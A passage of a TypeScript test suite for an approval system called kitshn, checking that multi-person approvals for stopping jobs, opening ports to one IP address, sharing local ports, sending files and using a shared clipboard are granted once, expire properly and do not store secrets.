  scenario("an invalid Job read should not make an approval", async (f) => {
    const result = await f.op("bot", "jobs.get", { cardId: "app" });
    expect({ ok: result.ok, requests: f.requests(), code: result.error?.code }).toEqual({
      ok: false,
      requests: [],
      code: "invalid",
    });
  });
  scenario("ordinary map approval works end to end with the switch off", async (f) => {
    f.unshare();
    putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
    f.flags.enabled = false;
    f.grant("garden", "kim", { asks: "owner" });
    f.restart();
    const read = () => f.op("kim", "jobs.list", { cardId: "app" });
    const asked = await read();
    expect(asked.askId).toBeDefined();
    expect(asked.identityRequest).toBeUndefined();
    expect(
      await f.op("owner", "ask.answer", {
        askId: asked.askId,
        answer: "approve",
        duration: "once",
        targetScope: "card",
        opScope: "op",
      }),
    ).toMatchObject({ ok: true });
    expect(await read()).toMatchObject({ ok: true });
    expect(f.requests()).toEqual([]);
    expect((await read()).askId).toBeDefined();
  });
});

for (const timed of [false, true])
  scenario(
    "a machine that lost kitshn closes live logs at the end of " + (timed ? "the share" : "the hour"),
    async (f) => {
      const cardId = "app";
      f.sites.plugins = [
        {
          plugin: "compose",
          version: "3.0.0",
          external: false,
          capability: { workload: ["compose"] },
          ops: [{ name: "compose.logs_live", mode: "session", level: "use" }],
        },
      ];
      f.restart();
      if (timed) f.share(TWO, { endsAt: Date.now() + HOUR / 3 });
      const stream = () => f.op("bot", "compose.logs_live", { cardId, key: f.thumbprint });
      const asked = await stream();
      await both(f, asked.askId);
      const grant = await stream();
      expect(grant).toMatchObject({ ok: true });
      expect(await f.opens(grant.data)).toMatchObject({ ok: true });
      const job = grant.data.jobId;
      f.report(job, { kind: "start" });
      const until = openLooks(f.sql, Date.now())[0]!.until;
      const projection = currentProjection(f.sql)!;
      const revoked = (at: number) =>
        projection.compileOffline(
          (graph) => revokedJobs(f.sql, graph, at, f.sessionHolds).get("box" as never) ?? [],
        );
      const now = until - 30_000;
      expect(revoked(now)).toEqual([]);
      expect(revoked(until)).toContain(job);
      const { LEASE_MS } = await import("@kitshn/core");
      const plan = projection.schedule(now, now + LEASE_MS, revoked, lookEndsAt(f.sql, "box" as never, now));
      const closes = plan.transitions.find(({ value }) => value.some((id) => id === job));
      expect((closes?.at ?? plan.expiresAt) - until).toBeLessThanOrEqual(0);
    },
  );

describe("a service or a machine whose only share needs several approvals", () => {
  const state = async (f: Fixture, who = "bot") => (await f.op(who, "state.read", {})).data;
  const ids = (list: { id: string }[]) => list.map(({ id }) => id);
  const access = async (f: Fixture, cardId: string) =>
    (await f.op("bot", "state.access", { _passive: true, cardId })).data;

  scenario("sees its Cards, as a person does on the map", async (f) => {
    putRoom(f.sql, { id: "attic", name: "Attic", parentRoomId: null });
    putCard(f.sql, card("hidden", { roomId: "attic" }));
    f.changed();
    const seen = await state(f);
    expect(ids(seen.cards)).toEqual(expect.arrayContaining(["app", "api"]));
    expect(ids(seen.cards)).not.toContain("hidden");
    expect(ids(seen.rooms)).toEqual(["garden"]);
    expect(seen.admin).toBe(false);
    expect((await access(f, "app")).kind).not.toBe("unavailable");
    expect((await access(f, "hidden")).kind).toBe("unavailable");
    // To see a Card asks nobody, and opens nothing.
    expect(f.requests()).toEqual([]);
    expect(await f.op("bot", "jobs.list", { cardId: "app" })).toMatchObject(asks);
  });
  scenario("sees nothing after the share ended, or while combined approvals are off", async (f) => {
    f.unshare();
    f.changed();
    expect((await state(f)).cards).toEqual([]);
    f.share(TWO);
    f.changed();
    expect(ids((await state(f)).cards)).toContain("app");
    putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
    f.changed();
    expect((await state(f)).cards).toEqual([]);
  });
  scenario("sees one approver, as with an ordinary share, and only that there is another", async (f) => {
    const seen = await state(f);
    expect(ids(seen.members)).toEqual(["all:signed-in", "bot", "jo"]);
    expect(seen.rooms[0].wires[0].requirements).toMatchObject([
      { memberId: "jo" },
      { memberId: expect.stringMatching(/^:hidden/) },
    ]);
  });
});

describe("a call that goes out again by itself", () => {
  const input = { cardId: "api", key: "COLOR", value: "red", preview: false };
  const call = async (f: Fixture, id: string, repeats = false) =>
    (
      await f.post("bot", "/op/values.set", JSON.stringify(input), {
        "x-kitshn-request-id": id,
        ...(repeats ? { "x-kitshn-repeat": "1" } : {}),
      })
    ).json<Answer>();
  scenario("uses the approvals once, and a second window asks nobody again", async (f) => {
    const first = await call(f, "window-one");
    expect((await call(f, "window-two")).askId).toBe(first.askId);
    await both(f, first.askId);
    expect(await call(f, "window-one", true)).toMatchObject({ ok: true });
    expect(await call(f, "window-two", true)).toMatchObject({ ok: false, error: { code: "approval" } });
    expect(f.requests()).toEqual(["consumed"]);
    // A person who does it again asks again.
    expect(await call(f, "window-three")).toMatchObject(asks);
  });
  scenario("finds the request that still waits", async (f) => {
    const { askId } = await call(f, "one");
    expect(await call(f, "two", true)).toMatchObject({ ok: false, askId });
    expect(f.requests()).toHaveLength(1);
  });
  scenario("asks nobody after the share changed", async (f) => {
    const { askId } = await call(f, "one");
    await both(f, askId);
    f.share([approval("owner")]);
    f.changed();
    expect(await call(f, "two", true)).toMatchObject({ ok: false, error: { code: "approval" } });
    expect(f.requests()).toHaveLength(1);
  });
});

describe("one exact thing on a machine", () => {
  const cardId = "box";
  const machine = (f: Fixture) => {
    machineOf(f);
    putCard(f.sql, card(cardId, { roomId: "garden", capabilities: { place: {} } }));
    f.sites.plugins = [
      {
        plugin: "beam",
        version: "3.0.0",
        external: false,
        capability: { targets: ["place"] },
        ops: [{ name: "beam.send", mode: "session", level: "use" }],
      },
      {
        plugin: "localhost",
        version: "3.0.0",
        external: false,
        capability: { workload: ["local-port"] },
        ops: [
          { name: "localhost.stop", mode: "call", level: "control" },
          { name: "localhost.share", mode: "call", level: "control" },
        ],
      },
    ];
    f.restart();
  };
  const page = async (f: Fixture, id: string | undefined) => {
    const { lines, undo } = (await f.view("jo", id!))!.decision!;
    return [...lines.map(({ text }) => text), JSON.stringify(undo)].join("\n");
  };
  const job = (f: Fixture, id: string, state: "running" | "succeeded", target = cardId) =>
    putJob(f.sql, {
      id,
      placeId: "box",
      cardId: target,
      kind: "exec.run",
      caller: "kim",
      state,
      progress: {},
      summary: "npm run import",
      createdAt: Date.now(),
      endedAt: state === "running" ? null : Date.now(),
    });

  scenario("Job stop dispatches once for the approved Job", async (f) => {
    machine(f);
    job(f, "first", "running");
    job(f, "second", "running");
    const sent = vi.spyOn(ConnectBridge.prototype, "stopJob").mockResolvedValue({});
    const stop = (jobId: string) => f.op("bot", "jobs.stop", { cardId, jobId });
    const asked = await stop("first");
    await both(f, asked.askId);
    expect(await stop("second")).toMatchObject(asks);
    const replies = await Promise.all([stop("first"), stop("first")]);
    expect(replies.filter(({ ok }) => ok)).toHaveLength(1);
    expect(sent.mock.calls).toEqual([["box", "first"]]);
  });

  scenario("job description follows the approver's visibility", async (f) => {
    machine(f);
    job(f, "runs", "running");
    f.grant("garden", "jo", { id: "jo", ops: ["jobs.stop"] });
    f.changed();
    const input = { cardId, jobId: "runs" };
    expect(await f.op("jo", "jobs.get", input)).toMatchObject({ ok: false });
    expect(await f.op("jo", "jobs.list", { cardId })).toMatchObject({ ok: false });
    const asked = await f.op("bot", "jobs.stop", input);
    expect(asked).toMatchObject(asks);
    const says = await page(f, asked.askId);
    expect(says).not.toMatch(/npm run import|kim started/);
    expect(says).toContain("Stops the Job runs.");
  });

  scenario("another port on the same card asks again before it ends", async (f) => {
    machine(f);
    const hostname = "dev.example.com";
    const capabilities = { workload: { driver: "local-port", hostname } };
    putCard(f.sql, card("port", { roomId: "garden", placeId: "box", capabilities: capabilities as never }));
    /** The machine says which port is open at the address. */
    const opens = (port: number) => {
      const rows = [{ cardId: "port", hostname, service: { kind: "port", port } }];
      const scope = exposureScopeKey("box" as never, "localhost");
      const blob = new TextEncoder().encode(JSON.stringify(rows)).buffer as ArrayBuffer;
      putPluginKv(f.sql, DAEMON_EXPOSURES_KIND, scope, blob);
      f.changed();
    };
    const stop = () => f.op("bot", "localhost.stop", { cardId: "port" });
    opens(3000);
    const asked = await stop();
    expect(asked).toMatchObject(asks);
    expect(await page(f, asked.askId)).toContain("3000");
    await both(f, asked.askId);
    opens(4000);
    const again = await stop();
    expect(again).toMatchObject(asks);
    expect(await page(f, again.askId)).toContain("4000");
    expect(f.sites.calls).toEqual([]);
  });

  scenario("same port stop twice dispatches once", async (f) => {
    machine(f);
    const capabilities = { workload: { driver: "local-port", hostname: "dev.example.com" } };
    putCard(f.sql, card("port", { roomId: "garden", placeId: "box", capabilities: capabilities as never }));
    f.changed();
    const stop = () => f.op("bot", "localhost.stop", { cardId: "port" });
    const asked = await stop();
    await both(f, asked.askId);
    const results = await Promise.all([stop(), stop()]);
    expect(results.filter(({ ok }) => ok)).toHaveLength(1);
    expect(f.sites.calls.filter((op) => op === "localhost.stop")).toHaveLength(1);
  });

  scenario("approved beam opens one Session and keeps the filename", async (f) => {
    machine(f);
    const send = (filename: string) =>
      f.op("bot", "beam.send", {
        cardId,
        filename,
        size: 5,
        key: f.thumbprint,
        sha256: "a".repeat(64),
      });
    const asked = await send("one.txt");
    await both(f, asked.askId);
    expect(await send("two.txt")).toMatchObject(asks);
    const results = await Promise.all([send("one.txt"), send("one.txt")]);
    const success = results.filter(({ ok }) => ok);
    expect(success).toHaveLength(1);
    const session = success[0]!.data;
    expect(await f.opens(session)).toMatchObject({ ok: true });
    expect(await f.opens(session)).toMatchObject({ ok: false });
  });

  scenario("clipboard slots, request records and History", async (f) => {
    machine(f);
    const text = "synthetic-clipboard-304612";
    const write = () => f.op("bot", "clipboard.write", { cardId, text });
    const asked = await write();
    await both(f, asked.askId);
    expect(await write()).toMatchObject({ ok: true });
    expect(await f.op("bot", "clipboard.write", { text: "personal" })).toMatchObject({ ok: true });
    expect((await f.op("kim", "clipboard.read", {})).data.empty).toBe(true);
    expect((await f.op("bot", "clipboard.read", {})).data.text).toBe("personal");
    expect((await f.op("owner", "clipboard.read", { cardId })).data.text).toBe(text);
    for (const table of [
      "changes",
      "asks",
      "request_parents",
      "request_rows",
      "request_operation_refs",
      "request_answers",
      "request_receipts",
    ]) {
      expect(JSON.stringify(f.sql.exec("SELECT * FROM " + table).toArray()), table).not.toContain(text);
    }
  });

  scenario("sends one file, and another content asks again", async (f) => {
    machine(f);
    const file = { cardId, filename: "notes.txt", size: 5, key: f.thumbprint };
    const send = (sha256?: string) => f.op("bot", "beam.send", { ...file, ...(sha256 ? { sha256 } : {}) });
    expect(await send()).toMatchObject({ ok: false, error: { code: "invalid" } });
    expect(f.requests()).toEqual([]);
    const asked = await send("a".repeat(64));
    expect(asked).toMatchObject(asks);
    const says = await page(f, asked.askId);
    for (const part of ["notes.txt", "inbox folder", "does not see what is in the file"])
      expect(says).toContain(part);
    await both(f, asked.askId);
    expect((await send("b".repeat(64))).askId).not.toBe(asked.askId);
    const opened = await send("a".repeat(64));
    expect(opened).toMatchObject({ ok: true, data: { kind: "session" } });
    expect(await f.opens(opened.data)).toMatchObject({ ok: true });
    expect(await send("a".repeat(64))).toMatchObject(asks);
  });

  scenario("the clipboard: writes one text, reads what is there then, and never shows a text", async (f) => {
    machine(f);
    const [old, text] = ["the old password", "a new password"];
    expect(await f.op("owner", "clipboard.write", { cardId, text: old })).toMatchObject({ ok: true });
    const write = (input = text) => f.op("bot", "clipboard.write", { cardId, text: input });
    const read = () => f.op("bot", "clipboard.read", { cardId });
    expect(await write("x".repeat(262_145))).toMatchObject({ ok: false, error: { code: "invalid" } });
    expect(f.requests()).toEqual([]);
    const asked = await write();
    const reads = await read();
    for (const [each, says] of [
      [asked, "takes the place of the text"],
      [reads, "often a password"],
    ] as const) {
      expect(each).toMatchObject(asks);
      expect(await page(f, each.askId)).toContain(says);
      await both(f, each.askId);
    }
    const stored = JSON.stringify(f.sql.exec("SELECT projection FROM request_operation_refs").toArray());
    for (const each of [old, text]) expect(stored).not.toContain(each);
    expect(await write("another text")).toMatchObject(asks);
    expect(await write()).toMatchObject({ ok: true });
    expect(await read()).toMatchObject({ ok: true, data: { text } });
    expect(await read()).toMatchObject(asks);
    // The own clipboard of the caller needs no share.
    expect(await f.op("bot", "clipboard.write", { text })).toMatchObject({ ok: true });
    expect(await f.op("bot", "clipboard.read", {})).toMatchObject({ ok: true, data: { text } });
    const clear = await f.op("bot", "clipboard.clear", { cardId });
    expect(clear).toMatchObject(asks);
    await both(f, clear.askId);
    expect(await f.op("bot", "clipboard.clear", { cardId })).toMatchObject({ ok: true });
  });

  scenario("stops a Job: whose it is, what stays, and nobody is asked for one that is over", async (f) => {
    machine(f);
    job(f, "runs", "running");
    job(f, "over", "succeeded");
    const stop = (jobId: string) => f.op("bot", "jobs.stop", { cardId, jobId });
    expect(await stop("over")).toMatchObject({ ok: false, error: { code: "invalid" } });
    expect(await stop("missing")).toMatchObject({ ok: false, error: { code: "not-found" } });
    expect(f.requests()).toEqual([]);
    const asked = await stop("runs");
    expect(asked).toMatchObject(asks);
    const says = await page(f, asked.askId);
    for (const part of ["npm run import", "kim started it", "does not go on from there"])
      expect(says).toContain(part);
    await both(f, asked.askId);
    // Too late: the approvals stop nothing else.
    job(f, "runs", "succeeded");
    expect(await stop("runs")).toMatchObject({ ok: false });
  });

  scenario("ends a local port", async (f) => {
    machine(f);
    const capabilities = { workload: { driver: "local-port", port: 3000, hostname: "dev.example.com" } };
    putCard(f.sql, card("port", { roomId: "garden", placeId: "box", capabilities: capabilities as never }));
    f.changed();
    const asked = await f.op("bot", "localhost.stop", { cardId: "port" });
    expect(asked).toMatchObject(asks);
    expect(await page(f, asked.askId)).toContain("Nobody reaches the port at its address any more");
  });

  describe("a port for one IP address", () => {
    const [here, there] = ["203.0.113.7", "198.51.100.4"];
    const game = (port: number, more: object = {}) =>
      card("game", {
        roomId: "garden",
        placeId: "box",
        capabilities: {
          workload: { driver: "port", hostname: "game.example.com", port, protocol: "tcp" },
        } as never,
        ...more,
      });
    const ready = (f: Fixture, protocol = V3_PROTOCOL) => {
      machineOf(f);
      putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
      putCard(f.sql, game(25565));
      f.sites.protocol = protocol;
      f.sites.plugins = [
        {
          plugin: "ports",
          version: "3.0.0",
          external: false,
          capability: { workload: ["port"] },
          ops: [{ name: "ports.open_door", mode: "call", level: "use" }],
        },
      ];
      f.restart();
      f.share(TWO, { who: "kim" });
    };
    const call = (f: Fixture, ip = here, who = "kim") => f.op(who, "ports.open_door", { cardId: "game", ip });
    const open = async (f: Fixture, ip = here) => {
      const asked = await call(f, ip);
      expect(asked, JSON.stringify(asked)).toMatchObject(asks);
      await both(f, asked.askId);
      const opened = await call(f, ip);
      expect(opened, JSON.stringify(opened)).toMatchObject({ ok: true });
      return asked.askId!;
    };
    interface Table {
      readonly cardId: string;
      readonly rows: readonly { readonly externalId: string; readonly level: string }[];
      readonly clientGrants?: {
        readonly grants: readonly { readonly op: string; readonly endsAt: number }[];
      };
    }
    interface Sent {
      readonly type: string;
      readonly tables: readonly Table[];
      readonly policy: { readonly transitions: readonly { at: number; value: { tables: Table[] } }[] };
    }
    const last = (f: Fixture) => (f.sites.sent as Sent[]).findLast(({ type }) => type === "grants")!;
    const doors = (tables: readonly Table[]) =>
      tables.find(({ cardId }) => cardId === "game")!.clientGrants?.grants.map(({ op }) => op) ?? [];

    scenario("says for whom and how long, and the machine hears the end before it opens", async (f) => {
      ready(f);
      const asked = await call(f);
      const text = await page(f, asked.askId);
      for (const part of [
        "Opens the port 25565 (TCP) for the IP address: 203.0.113.7",
        "Everybody behind that address reaches the port",
        "What somebody does over the port stays",
      ])
        expect(text).toContain(part);
      expect((await f.view("jo", asked.askId!))!.decision!.access).toEqual({ ms: 3_600_000 });
      await both(f, asked.askId);
      f.sites.sent.length = 0;
      expect(await call(f)).toMatchObject({ ok: true });
      const [look] = openLooks(f.sql, Date.now());
      expect(look).toMatchObject({ caller: "kim", cardId: "game", terminal: "ports.open_door", from: here });
      const sent = last(f);
      const { rows, clientGrants } = sent.tables.find(({ cardId }) => cardId === "game")!;
      expect(clientGrants!.grants).toMatchObject([
        { op: "ports.open_door:tcp/25565:203.0.113.7", externalId: "kim@example.com", endsAt: look!.until },
      ]);
      // No share: nothing else on this card opens for Kim.
      expect(rows.filter(({ externalId }) => externalId === "kim@example.com")).toEqual([]);
      expect(f.sites.calls.at(-1)).toBe("ports.open_door");
      expect(await call(f)).toMatchObject({ ok: true });
      expect(f.requests()).toEqual(["consumed"]);
    });

    scenario("another address asks anew, and End closes only its own", async (f) => {
      ready(f);
      const first = await open(f);
      await open(f, there);
      const both = ["ports.open_door:tcp/25565:198.51.100.4", "ports.open_door:tcp/25565:203.0.113.7"];
      expect(doors(last(f).tables).toSorted()).toEqual(both);
      expect(await f.op("kim", "card.look_end", { cardId: "game", request: first })).toMatchObject({
        ok: true,
      });
      await f.push();
      expect(doors(last(f).tables)).toEqual([both[0]]);
      expect(await call(f)).toMatchObject(asks);
    });

    const ends: Readonly<Record<string, (f: Fixture) => unknown>> = {
      "the hour": async (f) => f.advance(3_600_010),
      "the share": (f) => f.unshare(),
      "another port": (f) => putCard(f.sql, game(25566)),
      Pause: (f) => f.pause(true),
    };
    for (const [what, end] of Object.entries(ends))
      scenario(`is over with ${what}`, async (f) => {
        ready(f);
        await open(f);
        await end(f);
        f.changed();
        await f.settle();
        f.sites.sent.length = 0;
        await f.push();
        expect(doors(last(f).tables)).toEqual([]);
        f.pause(false);
        const again = await call(f);
        expect(again.ok).toBe(false);
      });

    scenario("the machine gets the end ahead, for when it cannot reach kitshn", async (f) => {
      ready(f);
      f.share(TWO, { who: "kim", endsAt: Date.now() + 60_000 });
      await open(f);
      const { transitions } = last(f).policy;
      const { until } = openLooks(f.sql, Date.now())[0]!;
      expect(doors(transitions.find(({ at }) => at === until)!.value.tables)).toEqual([]);
    });

    scenario("a failure on the machine says that the approvals still count", async (f) => {
      ready(f);
      const asked = await call(f);
      await both(f, asked.askId);
      f.sites.fails = true;
      const failed = await call(f);
      expect(failed).toMatchObject({ ok: false });
      expect(failed.error!.message).toMatch(
        /nft is missing\. The approvals count until .*try the same call again/,
      );
      f.sites.fails = false;
      expect(await call(f)).toMatchObject({ ok: true });
    });

    describe("with a share that needs a passkey says so, before it asks for the passkey", () => {
      const refusal = { ok: false, error: { code: "refused", message: DOOR_REFUSAL } };
      const verify = (maxAgeMs: number) =>
        [{ kind: "verification", methods: ["access-passkey"], maxAgeMs }] as const;
      const shares: Readonly<Record<string, (f: Fixture) => unknown>> = {
        "from before": (f) => {
          f.unshare();
          f.grant("garden", "kim", { level: "use", needsPasskey: true });
        },
        "of one day": (f) => f.share(verify(86_400_000), { who: "kim" }),
        "of ten minutes": (f) => f.share(verify(600_000), { who: "kim" }),
      };
      for (const [what, share] of Object.entries(shares))
        scenario(`a share ${what}`, async (f) => {
          ready(f);
          share(f);
          f.changed();
          for (const answer of [
            await call(f),
            await f.own("kim", "ports.open_door", { cardId: "game", ip: here }),
          ])
            expect(answer, JSON.stringify(answer)).toMatchObject(refusal);
          expect(f.requests()).toEqual([]);
          expect(f.sites.calls).not.toContain("ports.open_door");
        });

      scenario("also without combined approvals", async (f) => {
        ready(f);
        shares["from before"]!(f);
        putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
        f.flags.enabled = false;
        f.changed();
        expect(await call(f)).toMatchObject(refusal);
        expect(f.sites.calls).not.toContain("ports.open_door");
      });
    });

    scenario("asks nobody where it cannot work", async (f) => {
      ready(f, "4.21.0");
      expect((await call(f)).error!.message).toContain("Update that machine first");
      ready(f);
      expect((await call(f, "my-laptop")).error!.message).toContain("Name the IP address");
      for (const part of [{}, { port: 25565 }, { protocol: "tcp" }]) {
        const workload = { driver: "port", hostname: "game.example.com", ...part };
        putCard(f.sql, game(25565, { capabilities: { workload } }));
        expect((await call(f)).error!.message).toContain("names no port yet");
      }
      putCard(f.sql, game(25565));
      f.share(TWO);
      expect((await call(f, here, "bot")).error!.message).toContain("Only a person");
      expect(f.requests()).toEqual([]);
    });

    describe("beside other things", () => {
      const state = (f: Fixture, who: string) =>
        (readState(f.sql, loadGraph(f.sql), who as never, Date.now()).looks ?? []).map(
          ({ caller, from }) => `${caller} from ${from ?? "nowhere"}`,
        );
      const sentOps = (f: Fixture) =>
        (f.sites.sent as { type: string }[]).filter(({ type }) => type === "op").length;

      scenario("ports.set with another port ends the approval", async (f) => {
        ready(f);
        const set = { name: "ports.set", mode: "call", level: "control" };
        const first = f.sites.plugins![0] as { ops: object[] };
        f.sites.plugins = [{ ...first, ops: [...first.ops, set] }];
        f.restart();
        await open(f);
        const input = { cardId: "game", hostname: "game.example.com", port: 5432, protocol: "tcp" };
        const done = await f.op("owner", "ports.set", { ...input, srv: null, backup: null });
        expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
        await f.settle();
        await f.push();
        const other = await call(f, there);
        expect(await page(f, other.askId)).not.toContain("Opens the port 25565");
        expect(doors(last(f).tables)).toEqual([]);
        expect(state(f, "kim")).toEqual([]);
      });

      scenario("a card that an outside plugin manages too gets its entry", async (f) => {
        ready(f);
        const workload = { driver: "port", hostname: "game.example.com", port: 25565, protocol: "tcp" };
        const capabilities = { workload, "external:mods": {} };
        putCard(f.sql, game(25565, { capabilities }));
        f.changed();
        const asked = await call(f);
        await both(f, asked.askId);
        const answer = await call(f);
        expect(answer).toMatchObject({ ok: true });
        expect(doors(last(f).tables)).toHaveLength(1);
      });

      scenario("the real check before the call, with End, a Pause and other callers", async (f) => {
        ready(f);
        f.sites.real = true;
        const id = await open(f);
        expect(sentOps(f)).toBe(1);
        const { until } = openLooks(f.sql, Date.now())[0]!;
        const as = (leafId: string, ip: string) =>
          f.doorCall({
            op: "ports.open_door",
            cardId: "game",
            caller: { leafId, verifier: "person", externalId: leafId + "@example.com" },
            input: { ip },
          });
        await expect(as("kim", here)).resolves.toBeTruthy();
        await expect(as("kim", there)).rejects.toThrow(DOOR_REFUSAL);
        await expect(as("jo", here)).resolves.toBeTruthy();
        f.pause(true);
        await expect(as("kim", here)).rejects.toThrow(DOOR_REFUSAL);
        f.pause(false);
        f.advance(600_000);
        expect(await call(f)).toMatchObject({ ok: true });
        expect(openLooks(f.sql, Date.now())[0]!.until).toBe(until);
        expect(await f.op("kim", "card.look_end", { cardId: "game", request: id })).toMatchObject({
          ok: true,
        });
        await expect(as("kim", here)).rejects.toThrow(DOOR_REFUSAL);
      });

      const more: Readonly<Record<string, (f: Fixture) => unknown>> = {
        "an approver without a share": (f) => f.sql.exec("DELETE FROM wires WHERE id='jo'"),
        "another machine": (f) => {
          putCard(f.sql, card("box2", { roomId: "garden", capabilities: { place: {} } }));
          putCard(f.sql, game(25565, { placeId: "box2" }));
        },
        "another protocol": (f) => {
          const workload = { driver: "port", hostname: "game.example.com", port: 25565, protocol: "udp" };
          putCard(f.sql, game(25565, { capabilities: { workload } }));
        },
        "a deleted card": (f) => f.sql.exec("DELETE FROM cards WHERE id='game'"),
        "a lockdown": (f) => putMeta(f.sql, PAUSE_MODE_KEY, "lockdown"),
        "combined approvals off": (f) => {
          putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
          f.flags.enabled = false;
        },
      };
      for (const [what, end] of Object.entries(more))
        scenario(`is over with ${what}`, async (f) => {
          ready(f);
          await open(f);
          expect(doors(last(f).tables)).toHaveLength(1);
          await end(f);
          f.changed();
          await f.settle();
          f.sites.sent.length = 0;
          await f.push();
          const pushed = (f.sites.sent as Sent[]).filter(({ type }) => type === "grants");
          const left = pushed.flatMap(({ tables }) =>
            tables.flatMap((t) => t.clientGrants?.grants.map(({ op }) => op) ?? []),
          );
          expect(pushed).toHaveLength(1);
          expect(left).toEqual([]);
        });

      scenario("an ordinary share beside it: each ends alone, and the hour stays", async (f) => {
        ready(f);
        await open(f);
        const { until } = openLooks(f.sql, Date.now())[0]!;
        f.grant("garden", "kim", { id: "plain", level: "use" });
        f.changed();
        expect(await call(f)).toMatchObject({ ok: true });
        await f.push();
        expect(doors(last(f).tables)).toHaveLength(1);
        f.sql.exec("DELETE FROM wires WHERE id='plain'");
        f.changed();
        await f.push();
        const table = last(f).tables.find(({ cardId }) => cardId === "game")!;
        expect(table.rows.filter(({ externalId }) => externalId === "kim@example.com")).toEqual([]);
        expect(table.clientGrants!.grants[0]!.endsAt).toBe(until);
      });

      scenario("who reads about it", async (f) => {
        ready(f);
        await open(f);
        expect(["owner", "jo", "kim", "bot"].map((who) => `${who}: ${state(f, who).join()}`)).toEqual([
          "owner: kim from 203.0.113.7",
          "jo: kim from 203.0.113.7",
          "kim: kim from 203.0.113.7",
          "bot: ",
        ]);
      });

      scenario("texts of an address", async (f) => {
        ready(f);
        const all = ["2001:DB8::1", "2001:db8::1", "::ffff:203.0.113.7", "fe80::1%eth0", "203.0.113.0/24"];
        const said: string[] = [];
        for (const ip of all) {
          const asked = await call(f, ip);
          said.push(ip + ": " + (asked.askId ? "asks" : asked.error!.message));
        }
        const odd = await f.op("kim", "ports.open_door", { cardId: "game", ip: here, seconds: 999_999 });
        expect(said.map((each) => each.split(": ")[1])).toEqual([
          ...Array.from({ length: 4 }, () => "asks"),
          "Name the IP address in ip.",
        ]);
        expect(await page(f, odd.askId)).toContain("kitshn does not know what this input does");
      });

      scenario("the machine goes away as the port opens", async (f) => {
        ready(f);
        const asked = await call(f);
        await both(f, asked.askId);
        f.sites.real = true;
        const sessions = f.doorSessions();
        const { opens } = sessions;
        sessions.opens = (...a) => {
          f.sites.gone = true;
          return opens(...a);
        };
        const failed = await call(f);
        sessions.opens = opens;
        f.sites.gone = false;
        expect(await call(f)).toMatchObject({ ok: true });
        expect(failed.error!.message).not.toContain("Cannot read properties");
        expect(await call(f)).toMatchObject({ ok: true });
      });
    });

    scenario("an ordinary share opens it as before, with no end of ours", async (f) => {
      ready(f, "4.21.0");
      f.grant("garden", "kim", { id: "plain", level: "use" });
      expect(await call(f)).toMatchObject({ ok: true });
      expect(openLooks(f.sql, Date.now())).toEqual([]);
    });
  });

  describe("a local port at an address of its own", () => {
    const at = { cardId: "dev", hostname: "dev.example.com", port: 5173 };
    const HOUR = 3_600_000;
    const ready = (f: Fixture, protocol = V3_PROTOCOL) => {
      f.sites.protocol = protocol;
      machine(f);
      putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
      const capabilities = { workload: { driver: "local-port", hostname: at.hostname } };
      putCard(f.sql, card("dev", { roomId: "garden", placeId: "box", capabilities: capabilities as never }));
      f.changed();
    };
    const call = (f: Fixture, more: object = {}) => f.op("bot", "localhost.share", { ...at, ...more });
    /** The machine reports what it exposes, as after a call and each time that it connects. */
    const reports = (f: Fixture, approved?: string) =>
      f.reports("localhost", [
        {
          kind: "tunnel",
          cardId: "dev",
          hostname: at.hostname,
          service: { kind: "port", port: at.port },
          ...(approved === undefined ? {} : { approved }),
        },
      ]);
    /** The addresses that the machine lets through its tunnel. */
    const served = async (f: Fixture) => {
      f.sites.sent.length = 0;
      await f.push();
      type Sent = { type: string; tables: { cardId: string; tunnelHosts?: string[] }[] };
      const { tables } = (f.sites.sent as Sent[]).findLast(({ type }) => type === "grants")!;
      return tables.find(({ cardId: id }) => id === "dev")!.tunnelHosts;
    };
    const addresses = (f: Fixture) => daemonTunnels(f.sql, loadGraph(f.sql)).map(({ hostname }) => hostname);
    const open = async (f: Fixture) => {
      const asked = await call(f);
      expect(asked, JSON.stringify(asked)).toMatchObject(asks);
      await both(f, asked.askId);
      const opened = await call(f);
      expect(opened, JSON.stringify(opened)).toMatchObject({ ok: true });
      reports(f, asked.askId);
      expect(addresses(f)).toEqual([at.hostname]);
      expect(await served(f)).toEqual([at.hostname]);
      return asked.askId!;
    };

    scenario("asks for a port only somebody who may open one on that machine (K-2006)", async (f) => {
      ready(f);
      // jo reaches the card and not its machine. The owner reaches both.
      putCard(f.sql, card("box", { roomId: "shed", capabilities: { place: {} } }));
      const onCard = { targetKind: "card", targetId: "dev" };
      f.share(
        TWO.filter((each) => "memberId" in each && each.memberId === "jo"),
        onCard,
      );
      f.changed();
      expect(await call(f)).toMatchObject({ ok: false, error: { code: "refused" } });
      expect(f.requests()).toEqual([]);
      f.share(TWO, onCard);
      f.changed();
      await open(f);
      const config = { driver: "local-port", hostname: at.hostname, port: 5174 };
      const settings = { cardId: "dev", capability: "workload", config };
      const asked = await f.op("bot", "card.set_capability", settings);
      expect(await page(f, asked.askId)).toContain("Port of the machine: 5174");
    });

    scenario("a move to another machine names the port that it opens there", async (f) => {
      ready(f);
      putCard(f.sql, card("box2", { roomId: "garden", capabilities: { place: {} } }));
      putCard(
        f.sql,
        card("dev", {
          roomId: "garden",
          placeId: "box",
          capabilities: { workload: { driver: "local-port", hostname: at.hostname, port: 5174 } } as never,
        }),
      );
      f.changed();
      const asked = await f.op("bot", "card.set_place", { cardId: "dev", placeId: "box2" });
      expect(await page(f, asked.askId)).toContain("Port of the machine: 5174");
    });

    scenario("says what it opens, and the machine gets the end with it", async (f) => {
      ready(f);
      const asked = await call(f);
      const text = await page(f, asked.askId);
      for (const part of ["5173", at.hostname, "asks for no password", "can show the files of its folder"])
        expect(text).toContain(part);
      expect((await f.view("jo", asked.askId!))!.decision!.access).toEqual({ ms: HOUR });
      await both(f, asked.askId);
      expect(await call(f)).toMatchObject({ ok: true });
      const [look] = openLooks(f.sql, Date.now());
      expect(look).toMatchObject({ caller: "bot", cardId: "dev", terminal: "localhost.share" });
      const approved = { request: asked.askId, until: look!.until };
      expect(f.sites.inputs.at(-1)).toEqual({ ...at, approved });
      expect(await call(f)).toMatchObject({ ok: true });
      expect(f.sites.inputs.at(-1)).toEqual({ ...at, approved });
